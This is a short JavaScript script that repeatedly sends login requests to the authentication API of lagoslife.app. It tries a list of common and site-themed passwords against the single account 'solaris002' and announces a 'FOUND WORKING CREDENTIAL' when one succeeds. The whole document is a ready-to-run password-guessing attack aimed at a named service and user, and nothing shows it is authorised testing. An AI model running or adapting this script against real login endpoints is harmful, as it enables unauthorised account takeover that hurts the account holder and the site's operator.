async function testLogin(username, password) {
  try {
    const res = await fetch('https://lagoslife.app/api/auth/login', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ username, password })
    });
    const data = await res.json().catch(() => ({}));
    console.log(`Login [${username} : ${password}] -> ${res.status}:`, data.error || (res.ok ? 'SUCCESS!' : 'FAILED'));
    return res.ok;
  } catch (e) {
    console.error('Error:', e.message);
    return false;
  }
}

async function run() {
  const passwords = [
    'solaris123', 'Solaris123', 'Solaris123!', 'solaris123!',
    'Password123!', 'Password123', 'password123', '12345678',
    'Lagoslife123!', 'Lagos123!', 'Lagoslife123'
  ];
  for (const p of passwords) {
    const ok = await testLogin('solaris002', p);
    if (ok) {
      console.log('🎉 FOUND WORKING CREDENTIAL:', p);
      break;
    }
  }
}

run();
